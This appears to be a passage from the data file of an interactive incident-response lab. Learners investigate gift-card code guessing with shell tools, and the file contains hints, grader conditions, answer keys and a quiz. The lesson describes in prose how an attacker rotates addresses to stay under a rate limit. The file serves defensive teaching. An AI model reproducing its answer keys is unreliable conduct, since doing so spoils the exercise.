plan",id:"s-a-plan"},near:[{k:"if",cond:"exists(/home/learner/evidence/SHA256SUMS)",html:"The list lies in the evidence folder. Move it to <code>~/case</code>, and make it again there, without the line for itself."},{k:"if",cond:"exists(/home/learner/case/SHA256SUMS) && !lines(/home/learner/case/SHA256SUMS, 6)",html:"There are six files. Take all of them, with <code>*</code>."}],hints:["<code>sha256sum</code> takes many files at once.","Write the list outside of the evidence, so that it does not contain itself.","<code>cd ~/evidence; sha256sum * &gt; ~/case/SHA256SUMS; cd</code>"],learnHtml:"Read the README first. It tells you the unit of the times, the time zone and the limit of the shop, and you need all three later. Then take the checksums, before you open anything with a program that could change it.",answer:{cmds:["cd ~/evidence","sha256sum * > ~/case/SHA256SUMS","cd"]},titleHtml:"Take a checksum of every file in <code>~/evidence</code>, and keep the list as <code>~/case/SHA256SUMS</code>",detailHtml:"So you can prove later that nothing was changed."},{id:"victims",title:"Every customer writes the card code differently. Bring all codes from `tickets.txt` into the form `HL-XXXX-XXXX`, each once and sorted: `~/case/victims.txt`",type:"simulated_state",condition:"lines(/home/learner/case/victims.txt, 10) && sorted(/home/learner/case/victims.txt) && has(/home/learner/case/victims.txt, /^HL-52CY-2VV4\\n(HL-[A-Z0-9]{4}-[A-Z0-9]{4}\\n){8}HL-ZU7F-YJBA\\n?$/)",see:{t:"One pattern for messy codes",id:"s-one-pattern-for-messy-codes"},near:[{k:"if",cond:"lines(/home/learner/case/victims.txt, 13)",html:"Some customers wrote twice. Keep each code once, with <code>sort -u</code>."},{k:"if",cond:"exists(/home/learner/case/victims.txt) && !lines(/home/learner/case/victims.txt, 10)",html:"There are 10 different cards. Look at the tickets: small letters, spaces, and codes without any separator."}],hints:["<code>tr a-z A-Z &lt; evidence/tickets.txt</code> and then <code>grep -oE</code> with an optional <code>[ -]?</code> between the parts.","Remove the separators with <code>tr -d &#39; -&#39;</code>, and then sed: <code>s/^HL(.{4})/HL-\\1-/</code>.","<code>tr a-z A-Z &lt; evidence/tickets.txt | grep -oE &#39;HL[ -]?[A-Z0-9]{4}[ -]?[A-Z0-9]{4}&#39; | tr -d &#39; -&#39; | sed -E &#39;s/^HL(.{4})/HL-\\1-/&#39; | sort -u &gt; case/victims.txt</code>"],learnHtml:"Everything large, find, remove the separators, put them back, sort. Five small steps, and each one is easy to check. Run them one after the other and look at the output each time.",answer:{cmds:["tr a-z A-Z < evidence/tickets.txt | grep -oE 'HL[ -]?[A-Z0-9]{4}[ -]?[A-Z0-9]{4}' | tr -d ' -' | sed -E 's/^HL(.{4})/HL-\\1-/' | sort -u > case/victims.txt"]},titleHtml:"Every customer writes the card code differently. Bring all codes from <code>tickets.txt</code> into the form <code>HL-XXXX-XXXX</code>, each once and sorted: <code>~/case/victims.txt</code>"},{id:"missed",title:"In both days of the requests together: how many checks of a gift card (`/api/giftcard`) ended with 404?",type:"answer_submitted",prompt:"Checks",accept:["682"],see:{t:"Guessing codes",id:"s-guessing-codes"},near:[{k:"cmd",re:"^zcat (?!-f)(?!.*\\| ).*api-\\*",fl:"",html:"The second file is not packed. <code>zcat -f</code> takes both."},{k:"cmd",re:"grep -c.*404",fl:"",html:"That also finds 404 in ids and times. Ask jq for the field."}],hints:["<code>zcat -f evidence/api-* &gt; case/api.jsonl</code>","In jq: <code>select(.route == &quot;/api/giftcard&quot; and .status == 404)</code>","<code>jq -r &#39;select(.route == &quot;/api/giftcard&quot; and .status == 404) | .id&#39; case/api.jsonl | wc -l</code> prints <strong>682</strong>."],learnHtml:"A shop always has some wrong codes, because people mistype them. But hundreds in one night are a sign. The first file is packed. <code>zcat -f</code> reads both kinds, so you can put them into one file and work with that.",answer:{v:"682"},titleHtml:"In both days of the requests together: how many checks of a gift card (<code>/api/giftcard</code>) ended with 404?"},{id:"device",title:"Some customers mistype a code. One device does nothing else. Which one?",type:"answer_submitted",prompt:"Device",accept:["d-7f3a91c2","7f3a91c2"],see:{t:"Guessing codes",id:"s-guessing-codes"},near:[{k:"ans",v:"d-monitor1",html:"This is the monitoring of the shop. It makes many checks, but not one of them fails."},{k:"ans",v:"d-1e1c07d7",html:"Three wrong codes: a customer with a small screen. Look for hundreds."}],hints:["Print <code>.client.device</code> for these lines.","Then <code>sort | uniq -c | sort -rn | head</code>.","<code>jq -r &#39;select(.route == &quot;/api/giftcard&quot; and .status == 404) | .client.device&#39; case/api.jsonl | sort | uniq -c | sort -rn | head -3</code> puts <strong>d-7f3a91c2</strong> at the top."],learnHtml:"Now the same lines, counted per device. The customers have one, two or three wrong codes. And then there is one device with hundreds.",answer:{v:"d-7f3a91c2"},titleHtml:"Some customers mistype a code. One device does nothing else. Which one?"},{id:"ips",title:"From how many different addresses did this device come?",type:"answer_submitted",prompt:"Addresses",accept:["41"],see:{t:"Guessing codes",id:"s-guessing-codes"},near:[{k:"ans",v:"660",html:"These are the requests. Count each address once: <code>sort -u</code>."}],hints:["<code>select(.client.device == &quot;d-7f3a91c2&quot;)</code> and then the address.","Each address once, and count.","<code>jq -r &#39;select(.client.device == &quot;d-7f3a91c2&quot;) | .client.ip&#39; case/api.jsonl | sort -u | wc -l</code> prints <strong>41</strong>."],learnHtml:"One device, but how many addresses? A phone may change between home and train. This one was in a new place every few minutes.",answer:{v:"41"},titleHtml:"From how many different addresses did this device come?"},{id:"limit",title:"The shop blocks an address that makes 20 checks. What is the highest number of checks that one of these addresses made in one hour of the clock?",type:"answer_submitted",prompt:"Checks",accept:["19"],see:{t:"Guessing codes",id:"s-guessing-codes"},near:[{k:"ans",v:"20",html:"Then the address would have been blocked. Count it."}],hints:["The hour: <code>(.ts / 1000 | strftime(&quot;%d %H&quot;))</code>.","<code>.client.ip + &quot; &quot; + (...)</code> makes one text of both.","<code>jq -r &#39;select(.client.device == &quot;d-7f3a91c2&quot;) | .client.ip + &quot; &quot; + (.ts / 1000 | strftime(&quot;%d %H&quot;))&#39; case/api.jsonl | sort | uniq -c | sort -rn | head -3</code>. The first number is <strong>19</strong>."],learnHtml:"The README says that an address is blocked after 20 checks. Somebody else has read that too, or tried it out. Put address, day and hour into one text, and count the same texts.",answer:{v:"19"},titleHtml:"The shop blocks an address that makes 20 checks. What is the highest number of checks that one of these addresses made in one hour of the clock?"},{id:"found",title:"Which cards did the device find? Write their codes, sorted, to `~/case/found.txt`",type:"simulated_state",condition:"lines(/home/learner/case/found.txt, 14) && sorted(/home/learner/case/found.txt) && has(/home/learner/case/found.txt, /^HL-6K2R-XR4T$/m) && has(/home/learner/case/found.txt, /^HL-W8GX-C9ZW$/m)",see:{t:"Guessing codes",id:"s-guessing-codes"},near:[{k:"if",cond:'has(/home/learner/case/found.txt, /"/)',html:"The quotes are still there. Use <code>jq -r</code>."},{k:"if",cond:"has(/home/learner/case/found.txt, /HL-TEST-CARD/)",html:"Now the monitoring is in it too. Choose only the device."},{k:"if",cond:"lines(/home/learner/case/found.txt, 4)",html:"Only 4? The hits of 18 November are missing. Read both files."}],hints:["The hits have status 200.","Print <code>.query.code</code>, and sort.","<code>jq -r &#39;select(.client.device == &quot;d-7f3a91c2&quot; and .status == 200) | .query.code&#39; case/api.jsonl | sort &gt; case/found.txt</code>"],learnHtml:"Hundreds of guesses, and a few hits. For the thief, the whole night was only about these lines. For you, this list is the key to everything that follows.",answer:{cmds:["zcat -f evidence/api-* > case/api.jsonl",`jq -r 'select(.client.device == "d-7f3a91c2" and .status == 200) | .query.code' case/api.jsonl | sort > case/found.txt`]},titleHtml:"Which cards did the device find? Write their codes, sorted, to <code>~/case/found.txt</code>"},{id:"warn",title:"Some of these customers do not know it yet. Write the found cards that nobody has complained about to `~/case/warn.txt`",type:"simulated_state",condition:"lines(/home/learner/case/warn.txt, 5) && has(/home/learner/case/warn.txt, /^HL-6K2R-XR4T$/m) && has(/home/learner/case/warn.txt, /^HL-QVQN-BYP8$/m) && !has(/home/learner/case/warn.txt, /HL-ZU7F-YJBA/)",see:{t:"Compare the lists",id:"s-compare-the-lists"},near:[{k:"if",cond:"has(/home/learner/case/warn.txt, /^HL-ZU7F-YJBA\\n?$/)",html:"This is the opposite: a complaint about a card that the device never found. Interesting for the report. Switch the two files."},{k:"if",cond:"lines(/home/learner/case/warn.txt, 9)",html:"These are the cards that stand in both lists. Take <code>-23</code> and not <code>-12</code>."}],hints:["<code>comm</code> shows three columns, and the options switch columns off.","You want only the first column: <code>-23</code>.","<code>comm -23 case/found.txt case/victims.txt &gt; case/warn.txt</code>"],learnHtml:"Two sorted lists, three answers. The cards that only stand in your list belong to people who will be angry tomorrow. A mail from you today is much better. Look at the opposite list as well, you need it for the report.",answer:{cmds:["comm -23 case/found.txt case/victims.txt > case/warn.txt"]},titleHtml:"Some of these customers do not know it yet. Write the found cards that nobody has complained about to <code>~/case/warn.txt</code>"},{id:"fraud",title:"Which orders did the thief pay with these cards? Write them with the header to `~/case/fraud.csv`",detail:"Two of the cards were also used by their real owners, on Monday and Tuesday. Leave those orders out.",type:"simulated_state",condition:'lines(/home/learner/case/fraud.csv, 12) && has(/home/learner/case/fraud.csv, /^"?order"?[,;]/) && has(/home/learner/case/fraud.csv, /\\n"?7764\\b/) && has(/home/learner/case/fraud.csv, /\\n"?7775\\b/) && !has(/home/learner/case/fraud.csv, /Dale|Cook/)',see:{t:"Orders from Europe",id:"s-orders-from-europe"},near:[{k:"if",cond:"has(/home/learner/case/fraud.csv, /Dale|Cook/)",html:"The first two orders are from Monday and Tuesday, by the real owners. The attack had not even begun. Leave them out."},{k:"if",cond:"lines(/home/learner/case/fraud.csv, 11) && !has(/home/learner/case/fraud.csv, /order/)",html:"The orders are right. The header is missing."}],hints:["<code>csvformat -d &#39;;&#39; evidence/orders.csv | csvgrep -c card -f case/found.txt</code> gives 13 orders.","What do 11 of them have in common, that the first two do not? Look at the delivery address.","Add <code>| csvgrep -c ship_to -m &#39;Locker 14&#39; &gt; case/fraud.csv</code>."],learnHtml:"Semicolons, and one of them inside an address. csvkit can read that. First make a normal CSV, then keep the rows with a card from your list. Then look at them: two rows are different from the others.",answer:{cmds:["csvformat -d ';' evidence/orders.csv | csvgrep -c card -f case/found.txt | csvgrep -c ship_to -m 'Locker 14' > case/fraud.csv"]},titleHtml:"Which orders did the thief pay with these cards? Write them with the header to <code>~/case/fraud.csv</code>",detailHtml:"Two of the cards were also used by their real owners, on Monday and Tuesday. Leave those orders out."},{id:"loss",title:"What was bought with the stolen cards, in euros, all together?",type:"answer_submitted",prompt:"Euros",accept:["994.5","994.50","994,50","994,5"],see:{t:"Orders from Europe",id:"s-orders-from-europe"},near:[{k:"ans",v:"994",html:"The cents are missing. awk stopped at the comma. Turn it into a point first."},{k:"ans",v:"1049.5",html:"The orders of the two real owners are in your sum."}],hints:["<code>csvcut -c amount case/fraud.csv</code> prints only the amounts.","<code>tr -d &#39;&quot;.&#39; | tr , .</code> makes numbers that awk understands.","<code>csvcut -c amount case/fraud.csv | tr -d &#39;&quot;.&#39; | tr , . | awk &#39;{s += $1} END {print s}&#39;</code> prints <strong>994.5</strong>."],learnHtml:"Finance will ask this first. In this file, the comma is the decimal point, so awk would only read the part before it. Change it, and then add.",answer:{v:"994.5"},titleHtml:"What was bought with the stolen cards, in euros, all together?"},{id:"stop",title:"Which of these orders have **not** left the warehouse? Write only the order numbers, sorted, to `~/case/stop.txt`",type:"simulated_state",condition:"has(/home/learner/case/stop.txt, /^7766\\n7769\\n7771\\n7772\\n7775\\n?$/)",see:{t:"Which parcels can be stopped?",id:"s-which-parcels-can-be-stopped"},near:[{k:"if",cond:"has(/home/learner/case/stop.txt, /packed|waiting/)",html:"Only the numbers, so that the warehouse can use the list at once. Print <code>$1</code>."},{k:"if",cond:"has(/home/learner/case/stop.txt, /^7764|\\n7765/)",html:"These parcels are gone already. You want the states <code>packed</code> and <code>waiting</code>."},{k:"if",cond:"has(/home/learner/case/stop.txt, /^7769\\n/)",html:"<code>packed</code> means that the parcel is ready, but still in the building. Take it too, and take all orders from fraud.csv."}],hints:["The order numbers: <code>csvcut -c order case/fraud.csv | tail -n +2</code>. Both sides have to be sorted.","<code>join - &lt;(sort evidence/warehouse.txt)</code> adds the state. Then awk: <code>$2 != &quot;handed-over&quot;</code>.","<code>csvcut -c order case/fraud.csv | tail -n +2 | sort | join - &lt;(sort evidence/warehouse.txt) | awk &#39;$2 != &quot;handed-over&quot; {print $1}&#39; &gt; case/stop.txt</code>"],learnHtml:"Now it is urgent. Order numbers stand in both files, so <code>join</code> puts them together. Everything that is not <code>handed-over</code> can still be taken off the shelf.",answer:{cmds:[`csvcut -c order case/fraud.csv | tail -n +2 | sort | join - <(sort evidence/warehouse.txt) | awk '$2 != "handed-over" {print $1}' > case/stop.txt`]},titleHtml:"Which of these orders have <strong>not</strong> left the warehouse? Write only the order numbers, sorted, to <code>~/case/stop.txt</code>"},{id:"line",title:"Make `~/case/timeline.csv` with `time,source,host,event`: the first check of the device, the 14 cards that it found, and the 11 orders",detail:"Source `api` or `shop`, host `shop`. All times in UTC, sorted. Look at it in the **Timeline Viewer**.",type:"simulated_state",condition:'lines(/home/learner/case/timeline.csv, 27) && has(/home/learner/case/timeline.csv, /^time,source,host,event\\n"?2026-11-17T21:41:01Z"?,"?api/) && has(/home/learner/case/timeline.csv, /\\n"?2026-11-18T05:31:00Z"?,"?shop[^\\n]*7764/) && has(/home/learner/case/timeline.csv, /\\n"?2026-11-18T06:35:00Z"?,"?shop[^\\n]*7775[^\\n]*\\n?$/)',see:{t:"One timeline",id:"s-one-timeline"},near:[{k:"if",cond:"has(/home/learner/case/timeline.csv, /T06:31:00Z[^\\n]*7764/)",html:"This is the time of Hamburg. In UTC, the order was made one hour earlier."},{k:"if",cond:"has(/home/learner/case/timeline.csv, /21:41:01\\.\\d/)",html:"Without the parts of a second, please: <code>floor</code> before <code>todate</code>."},{k:"if",cond:"lines(/home/learner/case/timeline.csv, 26)",html:"One event is missing. Is the first check in it? And the header?"},{k:"if",cond:"lines(/home/learner/case/timeline.csv, 26) && !has(/home/learner/case/timeline.csv, /^time/)",html:"The first line has to be <code>time,source,host,event</code>."}],hints:["From the requests: <code>jq -r &#39;select(...) | [(.ts / 1000 | floor | todate), &quot;api&quot;, &quot;shop&quot;, &quot;card found &quot; + .query.code] | @csv&#39;</code>. The first check: the same with <code>head -1</code> and another text.","From the orders, with the spaces, commas, points and colons as separators: <code>csvcut -c placed,order case/fraud.csv | awk -F&#39;[ ,.:]&#39; &#39;NR &gt; 1 {printf &quot;2026-11-18T%02d:%s:00Z,shop,shop,order %s\\n&quot;, $4 - 1, $5, $6}&#39;</code>","First the header with <code>echo</code>, then <code>sort</code> over all pieces with <code>&gt;&gt;</code>. Remove the quotes of jq with <code>tr -d &#39;&quot;&#39;</code>, or the sorting goes wrong."],learnHtml:"Two sources, two ways to write a time. Make one small file for each, look at it, and then put them together. In November, Hamburg is one hour ahead of UTC, so 06:31 there is 05:31Z.",answer:{cmds:[`jq -r 'select(.client.device == "d-7f3a91c2") | [(.ts / 1000 | floor | todate), "api", "shop", "first check"] | @csv' case/api.jsonl | head -1 | tr -d '"' > case/a.csv`,`jq -r 'select(.client.device == "d-7f3a91c2" and .status == 200) | [(.ts / 1000 | floor | todate), "api", "shop", "card found " + .query.code] | @csv' case/api.jsonl | tr -d '"' >> case/a.csv`,`csvcut -c placed,order case/fraud.csv | awk -F'[ ,.:]' 'NR > 1 {printf "2026-11-18T%02d:%s:00Z,shop,shop,order %s\\n", $4 - 1, $5, $6}' > case/b.csv`,"echo time,source,host,event > case/timeline.csv","sort case/a.csv case/b.csv >> case/timeline.csv"]},titleHtml:"Make <code>~/case/timeline.csv</code> with <code>time,source,host,event</code>: the first check of the device, the 14 cards that it found, and the 11 orders",detailHtml:"Source <code>api</code> or <code>shop</code>, host <code>shop</code>. All times in UTC, sorted. Look at it in the <strong>Timeline Viewer</strong>."},{id:"share",title:"Other shops want to know what this looks like. Write the requests of the device to `~/share/calls.jsonl`, one object per line with only `time`, `ip`, `status` and `code`, and the code as `HL-****-9QXA`",detail:"The time as text, in UTC.",type:"simulated_state",condition:'lines(/home/learner/share/calls.jsonl, 660) && json(/home/learner/share/calls.jsonl) && has(/home/learner/share/calls.jsonl, /"time": ?"2026-11-17T21:41:01/) && has(/home/learner/share/calls.jsonl, /"code": ?"HL-\\*{4}-[A-Z0-9]{4}"/) && !has(/home/learner/share/calls.jsonl, /HL-[A-Z0-9]{4}-|"device"|"mail"|"id"|"ts"/)',see:{t:"What you may share",id:"s-what-you-may-share"},near:[{k:"if",cond:"has(/home/learner/share/calls.jsonl, /HL-[A-Z0-9]{4}-/)",html:"Some full codes are in it. Three of these cards still have money! Mask the middle part."},{k:"if",cond:"has(/home/learner/share/calls.jsonl, /^\\{\\n/)",html:"One object per line, please: <code>jq -c</code>."},{k:"if",cond:"lines(/home/learner/share/calls.jsonl, 646)",html:"Only the failed checks? The hits are a part of the picture. Take all requests of the device."},{k:"if",cond:'has(/home/learner/share/calls.jsonl, /"mail"|"device"|"id"/)',html:"There are more fields in it than the four. Build a new object."}],hints:["<code>{time: (...), ip: .client.ip, status, code: (...)}</code> builds a new object. <code>-c</code> keeps it on one line.","The code: <code>.query.code | sub(&quot;-.{4}-&quot;; &quot;-****-&quot;)</code>.","<code>jq -c &#39;select(.client.device == &quot;d-7f3a91c2&quot;) | {time: (.ts / 1000 | floor | todate), ip: .client.ip, status, code: (.query.code | sub(&quot;-.{4}-&quot;; &quot;-****-&quot;))}&#39; case/api.jsonl &gt; share/calls.jsonl</code>"],learnHtml:"Build a new object with four fields. What you do not name is not in it, so no mail address and no id can slip through. The code keeps its last part, so that two shops can compare their lists.",answer:{cmds:[`jq -c 'select(.client.device == "d-7f3a91c2") | {time: (.ts / 1000 | floor | todate), ip: .client.ip, status, code: (.query.code | sub("-.{4}-"; "-****-"))}' case/api.jsonl > share/calls.jsonl`]},titleHtml:"Other shops want to know what this looks like. Write the requests of the device to <code>~/share/calls.jsonl</code>, one object per line with only <code>time</code>, <code>ip</code>, <code>status</code> and <code>code</code>, and the code as <code>HL-****-9QXA</code>",detailHtml:"The time as text, in UTC."},{id:"rep",title:"Submit the incident report",type:"simulated_state",condition:"report.ok",see:{t:"The report",id:"s-the-report"},near:[],hints:["Device, addresses and time: from your steps, and the first line of the timeline.","The other card: <code>comm -13 case/found.txt case/victims.txt</code>.","Device d-7f3a91c2, 41 addresses, 21:41:01, each address stayed below 20, 994.50 euros, HL-ZU7F-YJBA. First stop the parcels and block the cards with money, and then limit the failed checks per device and for the whole shop."],learnHtml:"Open <strong>Incident report</strong> in the Apps menu. Most answers are in your files. For the card with another reason, run <code>comm</code> once more with other options. And for the last two questions, think of the person who has to act.",answer:{steps:["Device d-7f3a91c2, 41 addresses, 21:41:01, each address stayed below 20, 994.50 euros, HL-ZU7F-YJBA.","First stop the parcels and block the cards with money, and then limit the failed checks per device and for the whole shop."]},titleHtml:"Submit the incident report"}],flags:[],quiz:[{id:"q1",prompt:"Why did you look at the device and not at the address?",options:["A device cannot be changed by an attacker, but an address can","No address was over the limit. Only the device stayed the same","jq cannot group by address","Addresses are personal data, so they may not be counted"],correct:1,explanation:"Look for the thing that does not change. This time it was the device, because the attacker forgot it. Next time it may be the version of the app or the rhythm.",promptHtml:"Why did you look at the device and not at the address?",optionsHtml:["A device cannot be changed by an attacker, but an address can","No address was over the limit. Only the device stayed the same","jq cannot group by address","Addresses are personal data, so they may not be counted"],explHtml:"Look for the thing that does not change. This time it was the device, because the attacker forgot it. Next time it may be the version of the app or the rhythm."},{id:"q2",prompt:"The monitoring makes more than a hundred checks a day. Why is it not suspicious?",options:["Its address begins with 10, and such addresses are never dangerous","It always asks for the same card, and always gets 200","It has a name that sounds like monitoring","It only works during the day"],correct:1,explanation:"The behaviour fits the task. A name or an inner address alone proves nothing: attackers use both.",promptHtml:"The monitoring makes more than a hundred checks a day. Why is it not suspicious?",optionsHtml:["Its address begins with 10, and such addresses are never dangerous","It always asks for the same card, and always gets 200","It has a name that sounds like monitoring","It only works during the day"],explHtml:"The behaviour fits the task. A name or an inner address alone proves nothing: attackers use both."},{id:"q3",prompt:"Why was an order with a found card on Monday not a part of the fraud?",options:["Its card was not in found.txt","Orders on Mondays are checked by hand in the warehouse","The owner made it, before the attack began","It was cheaper than the other orders"],correct:2,explanation:"A match in one column is only a beginning. Time, name and delivery address have to fit too.",promptHtml:"Why was an order with a found card on Monday not a part of the fraud?",optionsHtml:["Its card was not in found.txt","Orders on Mondays are checked by hand in the warehouse","The owner made it, before the attack began","It was cheaper than the other orders"],explHtml:"A match in one column is only a beginning. Time, name and delivery address have to fit too."},{id:"q4",prompt:"What do you do with the customer whose card is empty for another reason?",options:["Count it as damage, so that the number is on the safe side","Delete the ticket, because it confuses the case","Leave it out, and answer the customer separately","Put the card on the list of the found ones"],correct:2,explanation:"The card was never found by the device. A report that mixes in a case that does not belong to it is wrong, even if it means well.",promptHtml:"What do you do with the customer whose card is empty for another reason?",optionsHtml:["Count it as damage, so that the number is on the safe side","Delete the ticket, because it confuses the case","Leave it out, and answer the customer separately","Put the card on the list of the found ones"],explHtml:"The card was never found by the device. A report that mixes in a case that does not belong to it is wrong, even if it means well."},{id:"q5",prompt:"Why do the other shops get the addresses, but not the full card codes?",options:["The codes contain letters","Addresses are always public, and codes never are","The file would be too large with the full codes in it","Addresses help them to block, but a full code is money"],correct:3,explanation:"Share what helps the reader to act. A code with money on it is like a password.",promptHtml:"Why do the other shops get the addresses, but not the full card codes?",optionsHtml:["The codes contain letters","Addresses are always public, and codes never are","The file would be too large with the full codes in it","Addresses help them to block, but a full code is money"],explHtml:"Share what helps the reader to act. A code with money on it is like a password."}],groups:[{title:"Preserve, and look at the victims",checks:["ev","victims"]},{title:"Find the device",checks:["missed","device","ips","limit"]},{title:"Follow the cards",checks:["found","warn","fraud","loss"]},{title:"Act and explain",checks:["stop","line","share","rep"]}],walk:`<ol>
<li><code>cd ~/evidence</code>, <code>cat README.txt</code>, <code>sha256sum * &gt; ~/case/SHA256SUMS</code>, <code>cd</code></li>
<li><code>tr</code>, <code>grep -oE</code>, <code>tr -d</code>, <code>sed</code>, <code>sort -u</code> on the tickets: 10 cards</li>
<li><code>zcat -f evidence/api-* &gt; case/api.jsonl</code>, then jq with route and status: 682</li>
<li>The same per device: d-7f3a91c2</li>
<li>Its addresses, each once: 41</li>
<li>Per address and hour: at most 19</li>
<li>The checks of this device with status 200: 14 cards</li>
<li><code>comm -23 case/found.txt case/victims.txt</code>: 5 cards</li>
<li><code>csvformat</code>, <code>csvgrep -f</code>, and again <code>csvgrep</code> for the locker: 11 orders</li>
<li>The sum of the amounts: 994.50 euros</li>
<li><code>join</code> with the warehouse: 7766, 7769, 7771, 7772 and 7775 are still there</li>
<li>The timeline with 26 events</li>
<li>New objects with four fields, and a masked code</li>
<li>The report</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to choose the right tool for each of six files</li>
<li>How to find one attacker behind many addresses</li>
<li>How to join logs, tables and mails into one answer</li>
<li>How to turn an answer into action: block, stop, warn, report</li>
</ul>
<h2 id="s-the-situation">The situation</h2>
<p>Harbourline has a shop, and the shop sells gift cards. A card is only a code, such as <code>HL-7K2M-9QXA</code>. Whoever knows the code can spend the money. This morning, customers write that their cards are empty.</p>
<p>In <code>~/evidence</code> you find:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>File</th>
<th>What it is</th>
<th>Tool</th>
</tr>
</thead>
<tbody><tr>
<td><code>README.txt</code></td>
<td>Where the files come from. Read it first</td>
<td><code>cat</code></td>
</tr>
<tr>
<td><code>api-2026-11-17.jsonl.gz</code>, <code>api-2026-11-18.jsonl</code></td>
<td>Requests of the shop app, one JSON object per line</td>
<td><code>zcat</code>, <code>jq</code></td>
</tr>
<tr>
<td><code>orders.csv</code></td>
<td>Orders. Semicolons, quotes, European numbers and dates</td>
<td>csvkit, awk</td>
</tr>
<tr>
<td><code>warehouse.txt</code></td>
<td>What has left the building. Plain columns</td>
<td>awk, <code>join</code></td>
</tr>
<tr>
<td><code>tickets.txt</code></td>
<td>Mails, written by people in a hurry</td>
<td><code>grep</code>, <code>sed</code>, <code>tr</code></td>
</tr>
</tbody></table></div>
<h2 id="s-a-plan">A plan</h2>
<ol>
<li><strong>Preserve.</strong> Checksums before anything else. Write only into <code>~/case</code>.</li>
<li><strong>Begin with what you know.</strong> The customers give you card codes.</li>
<li><strong>Find what does not fit.</strong> Who asks for cards that do not exist?</li>
<li><strong>Follow it.</strong> What did this device find, and what was bought with it?</li>
<li><strong>Act.</strong> What can still be stopped, and who has to be warned?</li>
<li><strong>Report.</strong> Few words, and only numbers that you can prove.</li>
</ol>
<p>Save what you find in small files: <code>victims.txt</code>, <code>found.txt</code>, <code>fraud.csv</code>. Each one is the input of the next step.</p>
<h2 id="s-one-pattern-for-messy-codes">One pattern for messy codes</h2>
<p>People write <code>HL-7K2M-9QXA</code>, <code>hl 7k2m 9qxa</code> and <code>HL7K2M9QXA</code>. Do not write three patterns. Make all of them the same first, and then search once:</p>
<ol>
<li><code>tr a-z A-Z</code> makes everything large.</li>
<li><code>grep -oE &#39;HL[ -]?[A-Z0-9]{4}[ -]?[A-Z0-9]{4}&#39;</code> finds a code with a hyphen, a space or nothing in between.</li>
<li><code>tr -d &#39; -&#39;</code> removes the separators.</li>
<li><code>sed -E &#39;s/^HL(.{4})/HL-\\1-/&#39;</code> puts them back in the right places.</li>
<li><code>sort -u</code> keeps each one once.</li>
</ol>
<h2 id="s-guessing-codes">Guessing codes</h2>
<p>Nobody has to steal a card if the shop tells everybody who asks whether a code exists. A program tries code after code. Most answers are 404, and a few are 200 with a balance. This is <strong>card cracking</strong>, and it is the same idea as guessing passwords (MITRE ATT&amp;CK T1110). In 2017, a bot did this to nearly 1,000 shops. Some of them saw four million requests in one hour.</p>
<p>Shops know this, so they limit the number of checks per address. Attackers know that too. They send their requests through many addresses (T1090), and each one stays just below the limit. So you will find nothing if you count per address.</p>
<p>Ask instead: <strong>what stays the same?</strong> The device, the version of the app, the rhythm, the time. Count per field, and one of them will stand out:</p>
<pre><code>zcat -f evidence/api-* | jq -r &#39;select(.status == 404) | .client.device&#39; | sort | uniq -c | sort -rn | head
</code></pre>
<p><code>zcat -f</code> reads packed and plain files together. Without <code>-f</code>, it stops at the plain one. To save time, unpack both into one file in <code>~/case</code> and work with that.</p>
<p>To count per address <strong>and</strong> hour, put both into one line of text: <code>.client.ip + &quot; &quot; + (.ts / 1000 | strftime(&quot;%d %H&quot;))</code>. The time is in milliseconds, so divide it by 1000.</p>
<h2 id="s-compare-the-lists">Compare the lists</h2>
<p>You have cards that customers complain about, and cards that the device found. <code>comm</code> needs two sorted files and gives you three answers:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>comm -12 found.txt victims.txt</code></td>
<td>Found, and somebody complained</td>
</tr>
<tr>
<td><code>comm -23 found.txt victims.txt</code></td>
<td>Found, but nobody has noticed yet. Warn them</td>
</tr>
<tr>
<td><code>comm -13 found.txt victims.txt</code></td>
<td>Somebody complained, but the device never found this card. Another reason</td>
</tr>
</tbody></table></div>
<p>The last list is as important as the others. Not every complaint of this morning belongs to this case.</p>
<h2 id="s-orders-from-europe">Orders from Europe</h2>
<p><code>orders.csv</code> has semicolons between the columns, and one address contains a semicolon too. So <code>cut</code> and plain awk go wrong. csvkit reads the quotes: <code>csvformat -d &#39;;&#39;</code> turns the file into a normal CSV, and <code>csvgrep -c card -f found.txt</code> keeps the rows whose card stands in your list.</p>
<p>A match is only a beginning. A real owner may have used the card before. Look at the time, the name and the address of each row.</p>
<p>The amounts look like <code>&quot;1.250,00&quot;</code>. For a sum, remove the point, turn the comma into a point, and then add: <code>tr -d &#39;&quot;.&#39; | tr , .</code>.</p>
<h2 id="s-which-parcels-can-be-stopped">Which parcels can be stopped?</h2>
<p>The warehouse list is not sorted, so sort it before <code>join</code>. Then every fraudulent order has its state next to it. This is the most urgent answer of the whole case: tell the warehouse before you write a single line of the report.</p>
<h2 id="s-one-timeline">One timeline</h2>
<p>The requests have milliseconds in UTC. The orders have the time of Hamburg, one hour ahead in November. Bring both into the form <code>2026-11-18T05:31:00Z</code>, add source, host and event, and sort. 646 failed checks do not belong into a timeline. The first one, the hits and the orders tell the story.</p>
<h2 id="s-what-you-may-share">What you may share</h2>
<p>Other shops can protect themselves if they know the addresses and the rhythm. They do not need full codes: some of these cards still have money on them. Build <strong>new</strong> objects with only the fields that you want, instead of removing fields from the old ones. Then you cannot forget one.</p>
<h2 id="s-the-report">The report</h2>
<p>Somebody will read it on a phone, between two meetings. So write: what happened, how much, since when, what has been done, and what has to change. Every number comes from a file in <code>~/case</code>, and with the checksums anybody can repeat your steps.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://owasp.org/www-project-automated-threats-to-web-applications/" target="_blank" rel="noopener noreferrer">OWASP: Automated threats to web applications</a></li>
<li><a href="https://grahamcluley.com/giftghostbot-malicious-bot-attempting-compromise-gift-cards-across-1000-websites/" target="_blank" rel="noopener noreferrer">GiftGhostBot, the bot of 2017, by Graham Cluley</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener noreferrer">NIST SP 800-61: Incident response</a></li>
</ul>
`,module:"27-text"}]};export{o as default};
